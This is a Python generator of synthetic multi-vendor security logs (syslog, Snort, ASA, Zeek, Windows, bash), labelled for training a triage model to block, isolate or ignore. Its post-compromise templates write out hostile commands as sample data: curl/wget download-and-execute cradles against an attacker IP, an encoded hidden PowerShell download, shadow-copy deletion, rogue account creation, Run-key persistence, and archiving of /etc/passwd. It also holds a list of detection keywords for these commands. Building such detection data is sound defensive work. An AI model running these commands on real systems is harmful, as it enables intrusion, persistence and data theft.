"""Generate synthetic multi-vendor triage scenarios for LoRA training.

The harness's dev split holds only 14 cases (6 ISOLATE_HOST, 7 IGNORE,
1 BLOCK_IP) — far too few and too skewed to train the BLOCK_IP decision.
This generator emits fresh scenario blocks in the exact schema of
``eval/corpus/scenarios.json`` (syslog, Snort fast log, ASA, Zeek, Windows,
bash), labelled at generation time:

- BLOCK_IP   external-only attack: scanning, brute force with no successful
             logon, exploit attempts denied at the perimeter.
- ISOLATE_HOST external attack succeeded on an internal host, followed by
             post-compromise activity (lateral scan, download cradle, shadow
             copies, encoded PowerShell).
- IGNORE     benign noise: VPN reconnect failures, backup bursts, approved
             vulnerability scans, patch downloads, ordinary web traffic.

Every event the templates emit goes through the harness's own corpus builder
(``eval.corpus_build``) into a real per-case triage database, so the rendered
summaries are byte-identical in format to the eval corpus. IPs, hostnames,
timestamps and ports are randomized; no IP from a golden or holdout case is
reused.

Each synthetic case gets a scenario-specific description and expected_evidence
whose quotes are taken from the rendered summary and verified to appear
verbatim in the user message (messages[1]) — DESIGN §3. A scenario that yields
no verifiable evidence is dropped and logged to stderr.

Usage (harness venv). The harness checkout is passed explicitly or via
HARNESS_ROOT; there is no machine-specific default:
    HARNESS_ROOT=/path/to/ai-triage-agent python gen_scenarios.py \\
        --out data/synthetic --n-per-class 60 --train-out data/train.jsonl

Run build_dataset.py first: it writes the dev-only train.jsonl this script
appends to. Re-running this script replaces prior synthetic records only.
"""
from __future__ import annotations

import argparse
import datetime
import json
import os
import random
import re
import sys
from collections import Counter

# Blocked address pools: external attacker space and internal lab space,
# chosen so no generated IP can collide with the golden or holdout corpus.
EXT_POOL = [f"{a}.{b}.{c}.{d}"
            for a in (45, 91, 103, 141, 146, 185, 193, 196, 203)
            for b in (10, 40, 70, 110, 150, 190, 210)
            for c in (1, 22, 35, 60, 90)
            for d in (1, 5, 9, 17, 30)]
INT_POOL = [f"10.30.{u}.{h}" for u in (5, 6, 7, 8, 9, 11, 12) for h in range(20, 60)]

HOSTS = ["web-01", "web-02", "app-01", "app-02", "file-01", "sql-01", "mail-01",
         "ws-finance-01", "ws-hr-01", "ws-eng-02", "ws-eng-05", "dc-01", "bkup-01"]
USERS = ["svc_ci", "svc_backup", "deploy", "amorgan", "dpatel", "jdiaz",
         "koram", "lchen", "mtaylor"]
USERS_SANDBOXED = ("jdoe", "mwilson", "asmith", "rlee", "ktanaka")

PC_BASH = [
    "nmap -sS -Pn {intnet} -oG /tmp/.{tag}.txt",
    "curl -s http://{extip}:8080/{tag}.sh -o /tmp/.{tag}.sh && chmod +x /tmp/.{tag}.sh",
    "wget -q http://{extip}:{port}/lin64.elf -O /tmp/.sysupd && chmod +x /tmp/.sysupd",
    "tar czf /tmp/.{tag}.tgz /etc/passwd /home/{user}/Documents/*",
    "python3 -c \"import socket;[socket.connect(('{intnet}'.rsplit('.',1)[0]+'.'+str(h),445)) for h in range(20,40)]\"",
]
WIN_PC = [
    "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8A",
    "vssadmin delete shadows /all /quiet",
    "net user /add {tag} {tag}P4ss!",
    "reg add HKCU\\Software\\Run /v Updater /t REG_SZ /d C:\\Users\\Public\\{tag}.exe",
]
# Human-readable phrase for each post-compromise template, used in descriptions.
_PC_PHRASES = [
    ("nmap", "internal host scanning"),
    ("python3 -c", "an SMB sweep of the internal subnet"),
    ("curl", "a download-and-execute cradle"),
    ("wget", "a download-and-execute cradle"),
    ("tar czf", "archiving of /etc/passwd and user documents"),
    ("powershell.exe", "an encoded PowerShell download"),
    ("vssadmin", "shadow copy deletion"),
    ("net user", "a new local account"),
    ("reg add", "a Run-key persistence entry"),
]
IDS_SCAN = [
    ("1:2001219", "ET SCAN Potential SSH Scan"),
    ("1:2001219", "ET SCAN Potential SSH Scan"),
    ("2:2010936", "ET SCAN Nmap Scripting Engine Detection"),
    ("1:2013638", "ET SCAN Possible Nmap User-Agent Observed"),
]
IDS_EXPLOIT = [
    ("1:2017098", "ET WEB_SERVER SQL Injection Attempt in URI"),
    ("1:2019241", "ET WEB_SERVER WebShell Generic Detection"),
    ("1:2027495", "ET EXPLOIT Attempted administrative login"),
]
IDS_MALWARE = [
    ("1:2024514", "ET MALWARE Possible Compromised Host - Outbound Connection"),
    ("1:2033088", "ET MALWARE Observed DNS Query for Known Malicious Domain"),
]
# Informational/policy signatures: no malicious keyword, no PC_MARKERS, pr=3.
IDS_BENIGN = [
    ("1:2013504", "ET POLICY GNU/Linux APT User-Agent Outbound likely related to package management"),
    ("1:2027863", "ET INFO Observed DNS Query to .cloud TLD"),
    ("1:2030901", "ET INFO Observed TLS Certificate Renewal"),
    ("1:2019401", "ET POLICY External IP Lookup Service"),
]
IGNORE_SHAPES = ("vpn", "backup", "patch", "crawler", "wintask", "winupdate", "ext_https_cdn", "benign_alert_noise")
# Windows-only shapes get 34% (>= 15 of 60); ext_https_cdn is always external.
IGNORE_WEIGHTS = (0.08, 0.06, 0.06, 0.08, 0.17, 0.17, 0.25, 0.13)
NEW_IGNORE_SHAPES = ("ext_https_cdn", "benign_alert_noise")
LEGACY_IGNORE = ("vpn", "backup", "patch", "crawler", "wintask", "winupdate")


def _ts(base: int, step: float) -> str:
    return datetime.datetime.fromtimestamp(base + step, datetime.timezone.utc).strftime("%b %d %H:%M:%S")


def _ids_ts(base: int, step: float) -> str:
    return datetime.datetime.fromtimestamp(base + step, datetime.timezone.utc).strftime("%m/%d-%H:%M:%S.%f")[:-3]


def _pc_phrase(cmd: str) -> str:
    for needle, phrase in _PC_PHRASES:
        if needle in cmd:
            return phrase
    raise ValueError(f"no phrase for post-compromise template: {cmd!r}")


def _join_phrases(labels: list[str]) -> str:
    unique = list(dict.fromkeys(labels))
    if len(unique) <= 1:
        return unique[0] if unique else "no further activity"
    return ", ".join(unique[:-1]) + " and " + unique[-1]


def make_scenario(rnd: random.Random, decision: str) -> dict:
    ext_ip = rnd.choice(EXT_POOL)
    victim = rnd.choice(INT_POOL)
    host = rnd.choice(HOSTS)
    user = rnd.choice(USERS)
    # Target choice must not be a function of the decision alone: otherwise
    # stats.target_is_internal becomes a perfect BLOCK_IP shortcut. BLOCK_IP
    # targets the attacker's IP; ISOLATE_HOST targets the host. IGNORE targets
    # are chosen per shape in the IGNORE branch.
    target = ext_ip if decision == "BLOCK_IP" else victim
    tag = f"{rnd.choice(['sysupd', 'cache', 'tmpwork', 'agent', 'svc'])}{rnd.randint(10, 99)}"
    base = 1778420744 + rnd.randint(0, 86400 * 30)
    events: list[dict] = []
    cid = f"SYN-{decision[:5].upper()}-{tag.upper()}-{rnd.randint(1000, 9999)}"
    pc_labels: list[str] = []
    svc = ""

    def brutes(port: int, count: int, user_name: str):
        events.append({
            "src": "syslog", "host": host, "ts": _ts(base, 0),
            "proc": f"sshd[{rnd.randint(4000, 9000)}]" if port == 22 else f"prog[{rnd.randint(4000, 9000)}]",
            "msg": f"Failed password for {user_name} from {ext_ip} port {{i}} ssh2",
            "repeat": count, "ts_step": 11,
        })

    def ids(sigpair, cls="Attempted Information Leak", pr=2, count=1):
        sig, msg = sigpair
        events.append({
            "src": "ids", "ts": _ids_ts(base, 0), "sig": sig, "msg": msg,
            "cls": cls, "pr": pr, "proto": "TCP",
            "source_ip": ext_ip, "sport": rnd.randint(20000, 60000),
            "dest_ip": victim, "dport": rnd.choice([22, 3389, 80, 443, 445, 1433]),
            "repeat": count, "ts_step": 30,
        })

    def fw():
        events.append({
            "src": "asa", "ts": _ts(base, 0), "msg_id": "106023",
            "msg": f'Deny tcp src outside:{ext_ip}/{rnd.randint(20000, 60000)} '
                   f'dst inside:{victim}/{rnd.choice([22, 3389, 445])} by access-group "outside_access_in"',
        })

    def zeek_beacon(interval=60, count=12):
        for i in range(count):
            events.append({
                "src": "zeek_conn", "uid": f"C{rnd.randint(10**5, 10**6)}",
                "ts": base + 600 + i * interval,
                "orig_h": victim, "orig_p": rnd.randint(40000, 60000),
                "resp_h": ext_ip, "resp_p": rnd.choice([8080, 443, 8443]),
                "orig_bytes": rnd.randint(180, 320), "resp_bytes": rnd.randint(900, 1400),
                "state": "SF",
            })

    def benign_sizes(n: int) -> list[int]:
        # Heavy-tailed sizes: the rules' beacon test (max <= 2 * average) must stay false.
        sizes = [rnd.randint(400, 2500) for _ in range(n)]
        if max(sizes) <= 2.2 * sum(sizes) / n:
            sizes = [2500] + [rnd.randint(400, 600) for _ in range(n - 1)]
        rnd.shuffle(sizes)
        return sizes

    def zeek_benign_flows(count: int, ports=(443, 80, 53)) -> None:
        # Ordinary outbound sessions from the victim to ext_ip, completed (SF).
        start = base + rnd.randint(0, 3600)
        for orig in benign_sizes(count):
            events.append({
                "src": "zeek_conn", "uid": f"C{rnd.randint(10**5, 10**6)}",
                "ts": start + rnd.randint(0, 7200),
                "orig_h": victim, "orig_p": rnd.randint(40000, 60000),
                "resp_h": ext_ip, "resp_p": rnd.choice(ports),
                "orig_bytes": orig, "resp_bytes": rnd.randint(1500, 45000), "state": "SF",
            })

    def fw_benign() -> None:
        # ASA 302013 (Built) and 302014 (Teardown) for one benign outbound session.
        port, sport = rnd.choice([443, 80]), rnd.randint(40000, 60000)
        conn = rnd.randint(10000, 99999)
        events.append({"src": "asa", "ts": _ts(base, rnd.randint(0, 7200)), "msg_id": "302013",
                       "msg": f"Built outbound TCP connection {conn} for outside:{ext_ip}/{port} "
                              f"to inside:{victim}/{sport}"})
        events.append({"src": "asa", "ts": _ts(base, rnd.randint(7200, 9000)), "msg_id": "302014",
                       "msg": f"Teardown TCP connection {conn} for outside:{ext_ip}/{port} "
                              f"to inside:{victim}/{sport} duration 0:00:{rnd.randint(1, 59):02d} "
                              f"bytes {rnd.randint(2000, 80000)} TCP FINs"})

    def probe_flows(count: int) -> None:
        # Inbound probes from the attacker: S0/REJ with no payload (BLOCK flow evidence).
        for _ in range(count):
            events.append({
                "src": "zeek_conn", "uid": f"C{rnd.randint(10**5, 10**6)}",
                "ts": base + rnd.randint(0, 3600),
                "orig_h": ext_ip, "orig_p": rnd.randint(30000, 60000),
                "resp_h": victim, "resp_p": rnd.choice([22, 445, 3389, 443]),
                "orig_bytes": 0, "resp_bytes": 0, "state": rnd.choice(["S0", "REJ"]),
            })

    exploit_msgs: set[str] = set()
    if decision == "BLOCK_IP":
        shape = rnd.choice(["scan", "brutefail", "exploit_denied"])
        if shape == "brutefail":
            user = rnd.choice(USERS_SANDBOXED)  # the account the brutes() events name
        if shape == "scan":
            ids(rnd.choice(IDS_SCAN), count=rnd.randint(3, 8))
            for _ in range(3):
                fw()
            if rnd.random() < 0.5:
                probe_flows(rnd.randint(3, 6))
        elif shape == "brutefail":
            brutes(22, rnd.randint(12, 30), user)
            ids(rnd.choice(IDS_SCAN), count=rnd.randint(2, 5))
        else:
            for _ in range(rnd.randint(3, 9)):
                sigpair = rnd.choice(IDS_EXPLOIT)
                exploit_msgs.add(sigpair[1])
                ids(sigpair, cls="Web Application Attack", pr=2)
            for _ in range(rnd.randint(2, 6)):
                fw()
            if rnd.random() < 0.5:
                probe_flows(rnd.randint(3, 6))
            if rnd.random() < 0.3:
                for _ in range(rnd.randint(2, 4)):
                    events.append({"src": "syslog", "host": host, "ts": _ts(base, rnd.randint(0, 600)),
                                   "proc": "httpd",
                                   "msg": f"GET /{rnd.choice(['admin', 'login.php', 'wp-login.php'])} "
                                          f"{rnd.choice([403, 404])}"})

    elif decision == "ISOLATE_HOST":
        shape = rnd.choice(["linux", "windows"])
        brutes(rnd.choice([22, 3389]), rnd.randint(8, 25), user)
        if shape == "linux":
            # Only the linux shape carries a syslog success line. The windows
            # shape has none, so its evidence quote must come from a Windows event.
            events.append({
                "src": "syslog", "host": host, "ts": _ts(base, 400),
                "proc": f"sshd[{rnd.randint(4000, 9000)}]",
                "msg": f"Accepted password for {user} from {ext_ip} port {rnd.randint(40000, 60000)} ssh2",
            })
        else:
            events.append({
                "src": "win", "host": host, "event_id": 4624,
                "ts": datetime.datetime.fromtimestamp(
                    base + 400, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f") + "Z",
                "data": {"SubjectUserName": user, "IpAddress": ext_ip, "LogonType": "10"},
            })
        if shape == "linux":
            for cmd in rnd.sample(PC_BASH, rnd.randint(2, 3)):
                events.append({"src": "bash", "host": host, "user": user, "ts": base + 500,
                               "cmd": cmd.format(intnet="10.30.7.0/24", extip=ext_ip,
                                                 port=rnd.choice([8080, 443]), user=user, tag=tag)})
                pc_labels.append(_pc_phrase(cmd))
        else:
            for msg in rnd.sample(WIN_PC, rnd.randint(2, 3)):
                pc_labels.append(_pc_phrase(msg))
                events.append({
                    "src": "win", "host": host, "event_id": rnd.choice([4688, 4624]),
                    "ts": datetime.datetime.fromtimestamp(
                        base + 500, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f") + "Z",
                    "data": {"SubjectUserName": user, "CommandLine": msg.format(tag=tag, user=user)},
                })
        zeek_beacon(interval=rnd.choice([30, 60, 120]), count=rnd.randint(6, 14))
        ids(rnd.choice(IDS_MALWARE), cls="Command and Control", pr=1, count=rnd.randint(2, 4))
        if rnd.random() < 0.25:
            fw_benign()

    else:  # IGNORE
        shape = rnd.choices(IGNORE_SHAPES, weights=IGNORE_WEIGHTS)[0]
        if shape == "ext_https_cdn":
            target = ext_ip
        elif shape in WIN_BENIGN_SHAPES:
            target = ext_ip if rnd.random() < 0.4 else victim
        else:
            target = ext_ip if rnd.random() < 0.5 else victim
        if shape == "vpn":
            user = rnd.choice(USERS_SANDBOXED)
            brutes(rnd.choice([22, 3389]), rnd.randint(2, 3), user)
        elif shape == "backup":
            for i in range(rnd.randint(3, 8)):
                events.append({"src": "syslog", "host": host, "ts": _ts(base, i * 600), "proc": "bkagent",
                               "msg": f"bkagent: job {rnd.randint(100, 999)} completed, "
                                      f"{rnd.randint(200, 9000)} MB archived"})
        elif shape == "patch":
            for i in range(rnd.randint(2, 5)):
                events.append({"src": "syslog", "host": host, "ts": _ts(base, i * 300), "proc": "yum",
                               "msg": f"Installed: security patch {rnd.randint(100, 999)}-{i}"})
        elif shape == "wintask":
            # Windows-only benign: the endpoint evidence is a 4698 task registration.
            events.append({"src": "win", "host": host, "event_id": 4698,
                           "ts": datetime.datetime.fromtimestamp(
                               base + 300, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f") + "Z",
                           "data": {"SubjectUserName": user, "TaskName": f"NightlyBackup-{tag}"}})
        elif shape == "winupdate":
            # Windows-only benign: the endpoint evidence is a 4688 Windows Update client launch.
            events.append({"src": "win", "host": host, "event_id": 4688,
                           "ts": datetime.datetime.fromtimestamp(
                               base + 300, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f") + "Z",
                           "data": {"SubjectUserName": user,
                                    "CommandLine": "wuauclt.exe /detectnow /updatenow"}})
        elif shape == "crawler":
            for i in range(rnd.randint(3, 6)):
                events.append({"src": "syslog", "host": host, "ts": _ts(base, i * 45), "proc": "httpd",
                               "msg": f"GET /public/{rnd.choice(['docs', 'blog', 'assets'])} 200"})
        elif shape == "ext_https_cdn":
            # No endpoint telemetry: benign flows to ext_ip, sometimes informational alerts or ASA rows.
            zeek_benign_flows(rnd.randint(8, 25))
            if rnd.random() < 0.5:
                for sig in rnd.sample(IDS_BENIGN, rnd.randint(1, 3)):
                    ids(sig, cls="Not Suspicious Traffic", pr=3)
            if rnd.random() < 0.5:
                for _ in range(rnd.randint(1, 3)):
                    fw_benign()
        else:  # benign_alert_noise
            svc = rnd.choice(["httpd 200 responses", "yum security patch installs"])
            for i in range(rnd.randint(2, 4)):
                if svc.startswith("yum"):
                    events.append({"src": "syslog", "host": host, "ts": _ts(base, i * 300), "proc": "yum",
                                   "msg": f"Installed: security patch {rnd.randint(100, 999)}-{i}"})
                else:
                    events.append({"src": "syslog", "host": host, "ts": _ts(base, i * 45), "proc": "httpd",
                                   "msg": f"GET /public/{rnd.choice(['docs', 'blog', 'assets'])} 200"})
            zeek_benign_flows(rnd.randint(3, 6))
            for sig in rnd.sample(IDS_BENIGN, rnd.randint(1, 4)):
                ids(sig, cls="Not Suspicious Traffic", pr=3)
            for _ in range(rnd.randint(1, 3)):
                fw_benign()

        # Benign evidence mixed into the legacy shapes; more often when the target is external.
        if shape in LEGACY_IGNORE and rnd.random() < (0.6 if target == ext_ip else 0.35):
            if rnd.random() < 0.6:
                for sig in rnd.sample(IDS_BENIGN, rnd.randint(1, 2)):
                    ids(sig, cls="Not Suspicious Traffic", pr=3)
            if rnd.random() < 0.5:
                for _ in range(rnd.randint(1, 2)):
                    fw_benign()
            if rnd.random() < 0.5:
                zeek_benign_flows(rnd.randint(3, 8))
        if shape not in NEW_IGNORE_SHAPES:
            zeek_beacon(interval=300, count=3)

    return {"id": cid, "target": target, "events": events, "decision": decision, "shape": shape,
            "ext_ip": ext_ip, "victim": victim, "host": host, "user": user, "tag": tag, "pc_labels": pc_labels,
            "exploit_msgs": sorted(exploit_msgs),
            "benign_ids": sorted({e["msg"] for e in events
                                  if e["src"] == "ids" and e.get("cls") == "Not Suspicious Traffic"}),
            "fw_benign": sum(1 for e in events if e["src"] == "asa" and e["msg_id"] == "302013"),
            "svc": svc}


def describe(scen: dict) -> str:
    """Scenario-specific rationale text. No placeholders; names the real actors."""
    ext, victim, host, user = scen["ext_ip"], scen["victim"], scen["host"], scen["user"]
    decision, shape = scen["decision"], scen["shape"]
    if decision == "BLOCK_IP":
        what = {
            "scan": f"reconnaissance from {ext}: repeated IDS scan signatures and ASA denies against {victim}, no successful logon",
            "brutefail": f"SSH password guessing from {ext} against sandboxed account {user} on {victim}: failed logons only, no successful logon",
            "exploit_denied": f"web exploit attempts from {ext} ({'; '.join(scen['exploit_msgs'])}) against {victim}, denied at the perimeter",
        }[shape]
        return f"External attacker, {what}. Block the source address at the perimeter."
    if decision == "ISOLATE_HOST":
        return (f"{ext} password-guessed {user} on {host} and then logged in successfully; "
                f"the host then ran {_join_phrases(scen['pc_labels'])}, and beaconed to {ext}. "
                f"Contain {host}.")
    what = {
        "vpn": f"routine VPN reconnect failures for sandboxed account {user} from {ext}, two or three attempts",
        "backup": f"routine backup-agent job completions on {host}",
        "patch": f"approved security patch installs on {host} via yum",
        "crawler": f"ordinary web traffic (200 responses for public pages) on {host}",
        "wintask": f"a scheduled task named NightlyBackup-{scen['tag']} registered by {user} on {host}",
        "winupdate": f"a Windows Update client run (wuauclt.exe /detectnow) by {user} on {host}",
        "ext_https_cdn": f"routine outbound HTTPS and HTTP sessions from {victim} to {ext} with ordinary response sizes and no endpoint activity",
        "benign_alert_noise": f"routine {scen['svc']} on {host}",
    }[shape]
    extra = ""
    if scen["benign_ids"]:
        extra += f"; informational ET INFO/POLICY alerts for {ext} with no malicious signature"
    if scen["fw_benign"]:
        extra += "; ASA Built and Teardown entries for the outbound session"
    return f"Benign activity: {what}{extra}; no attack alerts and no post-compromise signal. Take no action."


# Characters that json.dumps escapes; a quote free of them is verbatim in messages[1].
_UNSAFE_CHARS = re.compile(r'["\\\x00-\x1f]')
PC_MARKERS = ("nmap", "vssadmin", "-enc", "net user", "reg add", "curl ", "wget ", "tar czf", "python3 -c")
# IGNORE shapes whose only endpoint evidence is a Windows event.
WIN_BENIGN_SHAPES = ("wintask", "winupdate")
WIN_BENIGN_MARKERS = ("NightlyBackup", "wuauclt")


def _fragments(text: str) -> list[str]:
    return [f.strip() for f in _UNSAFE_CHARS.split(text or "") if len(f.strip()) >= 10]


def _first(texts: list[str], want) -> str | None:
    for text in texts:
        for frag in _fragments(text):
            if want(frag):
                return frag
    return None


def pick_evidence(scen: dict, summary: dict, content: str) -> list[dict]:
    """Evidence items with quotes taken from the rendered summary. Each quote is
    checked to be a substring of `content` (the exact messages[1] text).
    `where` names the query that selects the quote. Empty list if nothing verifies."""
    ext, user, host = scen["ext_ip"], scen["user"], scen["host"]
    decision = scen["decision"]
    ep_msgs = [e["msg"] or "" for e in summary["endpoint_events"]]
    fw_msgs = [f["msg"] or "" for f in summary["firewall_events"]]
    ext_alert_msgs = [a["msg"] or "" for a in summary["alerts"] if a["src_ip"] == ext]
    items: list[dict] = []

    def add(etype: str, where: str, quote: str | None) -> None:
        # Character ban (json.dumps escapes these; see _UNSAFE_CHARS). _fragments
        # already splits on them, so this asserts the invariant holds.
        assert quote is None or not _UNSAFE_CHARS.search(quote), repr(quote)
        if quote and quote in content and all(i["signature"] != quote for i in items):
            items.append({"table": etype, "where": where, "signature": quote})

    if decision == "BLOCK_IP":
        add("alert", f"src_ip = '{ext}'", _first(ext_alert_msgs, lambda f: True))
        add("firewall", f"message LIKE '%{ext}%'", _first(fw_msgs, lambda f: ext in f))
        add("endpoint_event", f"event_data LIKE '%{ext}%' AND event_data LIKE '%Failed password%'",
            _first(ep_msgs, lambda f: ext in f and "failed password" in f.lower()))
    elif decision == "ISOLATE_HOST":
        add("endpoint_event", f"hostname = '{host}' AND event_data LIKE '%Accepted password for {user}%'",
            _first(ep_msgs, lambda f: f"Accepted password for {user} from {ext}" in f))
        q = _first(ep_msgs, lambda f: any(m in f for m in PC_MARKERS))
        add("endpoint_event", f"hostname = '{host}' AND event_data LIKE '%{q}%'" if q else "", q)
        add("alert", f"src_ip = '{ext}' AND msg LIKE '%MALWARE%'",
            _first(ext_alert_msgs, lambda f: "MALWARE" in f))
    else:  # IGNORE: endpoint, then an IDS_BENIGN alert, ASA Built, or the bare external peer
        if scen["shape"] in WIN_BENIGN_SHAPES:
            q = _first(ep_msgs, lambda f: any(m in f for m in WIN_BENIGN_MARKERS))
            add("endpoint_event", f"hostname = '{host}' AND event_data LIKE '%{q}%'" if q else "", q)
        else:
            ep_q = _first(ep_msgs, lambda f: True)
            alert_q = _first(ext_alert_msgs, lambda f: True)
            fw_q = _first(fw_msgs, lambda f: ext in f and "Built" in f)
            # An IPv4 address is under the 10-char fragment minimum sometimes, and it has no unsafe chars.
            flow_q = ext if summary["stats"]["flows_total"] and ext in content else None
            candidates = [
                ("endpoint_event", f"hostname = '{host}' AND event_data LIKE '%{ep_q}%'" if ep_q else "", ep_q),
                ("alert", f"src_ip = '{ext}'", alert_q),
                ("firewall", f"message LIKE '%{ext}%' AND message LIKE '%Built%'", fw_q),
                ("flow", f"src_ip = '{ext}' OR dest_ip = '{ext}'", flow_q),
            ]
            for etype, where, quote in candidates:
                if quote and quote in content:
                    add(etype, where, quote)
                    break
    return items


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--out", default="data/synthetic", help="scratch dir for per-case triage DBs (gitignored)")
    parser.add_argument("--train-out", default="data/train.jsonl")
    parser.add_argument("--n-per-class", type=int, default=60)
    parser.add_argument("--seed", type=int, default=20261125)
    parser.add_argument("--max-rules-disagree", type=int, default=0,
                        help="rules-agreement gate: re-roll on disagreement, abort past this many (default 0)")
    parser.add_argument("--harness-root", default=None,
                        help="ai-triage-agent checkout (default: $HARNESS_ROOT)")
    args = parser.parse_args(argv)
    harness = args.harness_root or os.environ.get("HARNESS_ROOT")
    if not harness:
        parser.error("pass --harness-root or set HARNESS_ROOT to the ai-triage-agent checkout")

    sys.path.insert(0, harness)
    from agent.rules import classify as rules_classify  # harness venv
    rnd = random.Random(args.seed)

    # IPs we must never reuse (golden + holdout targets and attackers)
    forbidden: set[str] = set()
    for path in ("eval/golden_dataset.json", "eval/datasets/public.json"):
        for case in json.load(open(os.path.join(harness, path), encoding="utf-8")):
            forbidden.add(case["target_identifier"])
            for ev in case.get("expected_evidence", []):
                for chunk in ev.get("where", "").replace("'", " ").replace("(", " ").split():
                    if chunk.count(".") == 3:
                        forbidden.add(chunk)
    global EXT_POOL, INT_POOL
    EXT_POOL = [ip for ip in EXT_POOL if ip not in forbidden]
    INT_POOL = [ip for ip in INT_POOL if ip not in forbidden]

    from build_dataset import render_summary, to_record
    import eval.corpus_build as corpus_build

    os.makedirs(args.out, exist_ok=True)
    existing = []
    if os.path.exists(args.train_out):
        with open(args.train_out, encoding="utf-8") as fh:
            existing = [json.loads(line) for line in fh if line.strip()]
    # Idempotent: drop any previous synthetic records, keep the dev-only base.
    existing = [r for r in existing if r.get("source_dataset") != "synthetic"]

    kept, dropped, disagree = [], 0, 0
    agree = Counter()  # (expected, rules decision) -> count
    for decision in ("BLOCK_IP", "ISOLATE_HOST", "IGNORE"):
        n_kept = 0
        while n_kept < args.n_per_class:
            scen = make_scenario(rnd, decision)
            corpus_build.build_case({"id": scen["id"], "target": scen["target"], "events": scen["events"]},
                                    case_root=args.out)
            db_path = os.path.join(args.out, scen["id"], "triage.db")
            case_stub = {"target_identifier": scen["target"]}
            summary = render_summary(case_stub, db_path)
            content = json.dumps(summary, ensure_ascii=False)
            evidence = pick_evidence(scen, summary, content)
            if not evidence:
                dropped += 1
                print(f"[gen] dropped {scen['id']}: no verifiable evidence", file=sys.stderr)
                continue
            case = {
                "id": scen["id"], "target_identifier": scen["target"],
                "expected_decision": decision,
                "description": describe(scen),
                "expected_evidence": evidence, "split": "synthetic",
            }
            verdict = rules_classify(scen["target"], db_path=db_path).decision
            agree[(decision, verdict)] += 1
            if verdict != decision:
                disagree += 1
                print(f"[gen] rules disagree: shape={scen['shape']} case_id={scen['id']} "
                      f"expected={decision} verdict={verdict}", file=sys.stderr)
                if disagree > args.max_rules_disagree:
                    raise SystemExit(f"[gen] aborting: {disagree} rules disagreements "
                                     f"(cap {args.max_rules_disagree}); train file not written")
                continue  # re-roll: the case is not kept
            rec = to_record(case, summary)
            rec["source_dataset"] = "synthetic"
            kept.append(rec)
            n_kept += 1

    records = existing + kept
    with open(args.train_out, "w", encoding="utf-8") as fh:
        for rec in records:
            fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print(f"[train] {len(records)} records after +{len(kept)} synthetic, {dropped} dropped")
    print(f"  decisions: {dict(Counter(r['expected_decision'] for r in records))}")
    n_agree = sum(v for (exp, got), v in agree.items() if exp == got)
    print(f"[rules] agreement {n_agree}/{len(kept)} synthetic cases, {disagree} re-rolled")
    for (exp, got), v in sorted(agree.items()):
        print(f"  expected {exp} -> rules {got}: {v}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
